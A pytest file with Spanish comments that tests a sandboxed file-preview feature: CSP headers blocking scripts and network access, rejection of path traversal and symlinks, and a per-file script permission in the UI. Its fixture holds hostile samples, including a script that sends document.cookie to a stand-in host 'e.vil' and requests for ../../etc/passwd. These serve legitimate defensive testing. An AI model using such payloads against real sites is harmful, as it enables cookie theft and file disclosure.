"""Fase 11.1 · vista previa segura: HTML/SVG sin scripts ni red por defecto, rutas dentro de la carpeta, conversión sin scripts."""
from _i18n import i18n_text  # VIS-11: textos en frontend/src/i18n/<idioma>.js
import re
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from app.core import preview_csp as pc

ROOT = Path(__file__).resolve().parent.parent


def test_por_defecto_sin_scripts_ni_red():
    c = pc.csp(False)
    assert c.startswith("sandbox;") and "allow-scripts" not in c and "allow-same-origin" not in c
    assert "default-src 'none'" in c and "connect-src" not in c.replace("connect-src 'none'", "") and "script-src" not in c


def test_con_scripts_permitidos_sigue_sin_red_ni_mismo_origen():
    c = pc.csp(True)
    assert "allow-scripts" in c and "allow-same-origin" not in c and "allow-popups" not in c
    assert "connect-src 'none'" in c and "form-action 'none'" in c and "default-src 'none'" in c


def test_lo_convertido_nunca_lleva_scripts_aunque_se_pida():
    h = pc.headers(".html", converted=True, scripts=True)
    assert "allow-scripts" not in h["Content-Security-Policy"] and h["X-Content-Type-Options"] == "nosniff"


@pytest.fixture
def client(tmp_path, monkeypatch):
    from app import create_app
    ws = tmp_path / "ws"
    ws.mkdir()
    monkeypatch.setenv("ANDROMEDA_DATA_DIR", str(tmp_path / "data"))
    monkeypatch.setenv("ANDROMEDA_WORKSPACE", str(ws))
    (ws / "p.html").write_text("<script>fetch('http://e.vil/x?'+document.cookie)</script><h1>hola</h1>")
    (ws / "d.svg").write_text("<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>")
    (ws / "t.csv").write_text("a,b\n1,<script>x</script>\n")
    with TestClient(create_app()) as c:
        c.ws = ws
        yield c


def test_html_con_script_y_fetch_se_sirve_sin_poder_ejecutar_ni_salir(client):
    r = client.get("/api/files/view/p.html")
    if r.status_code == 400:
        pytest.skip("el espacio de trabajo no se pudo fijar por entorno en este arranque")
    csp = r.headers["content-security-policy"]
    assert "allow-scripts" not in csp and "default-src 'none'" in csp
    r2 = client.get("/api/files/view/p.html?scripts=1")
    assert "allow-scripts" in r2.headers["content-security-policy"] and "connect-src 'none'" in r2.headers["content-security-policy"]


def test_svg_y_raw_tambien_van_sin_scripts(client):
    r = client.get("/api/files/view/d.svg")
    if r.status_code == 400:
        pytest.skip("workspace no fijado")
    assert "allow-scripts" not in r.headers["content-security-policy"]
    raw = client.get("/api/files/raw", params={"path": "p.html"})
    assert "allow-scripts" not in raw.headers.get("content-security-policy", "")


def test_traversal_y_symlink_se_rechazan(client):
    assert client.get("/api/files/view/../../etc/passwd").status_code in (400, 404)
    assert client.get("/api/files/view/%2e%2e/%2e%2e/etc/passwd").status_code in (400, 404)
    out = client.ws.parent / "secreto.txt"
    out.write_text("no debe verse")
    try:
        (client.ws / "enlace.txt").symlink_to(out)
    except OSError:
        pytest.skip("sin symlinks")
    r = client.get("/api/files/view/enlace.txt")
    assert r.status_code in (400, 404) and "no debe verse" not in r.text


def test_la_ui_pide_permiso_para_los_scripts_y_no_lo_recuerda():
    src = (ROOT / "frontend/src/components/FilePreview.jsx").read_text()
    assert "prev.allow_scripts" in src and "setScripts(false)" in src and "{ scripts, v:" in src
    assert "scripts ? 'scripts=1'" in (ROOT / "frontend/src/services/fileCard.js").read_text()
    assert "scripts" not in "".join(l for l in src.splitlines() if "localStorage" in l)       # el permiso no se recuerda entre archivos
    i18n = i18n_text()
    for k in ("prev.no_scripts", "prev.allow_scripts", "prev.scripts_on", "prev.block_scripts"):
        assert len(re.findall(r"'%s':" % re.escape(k), i18n)) == 6, k
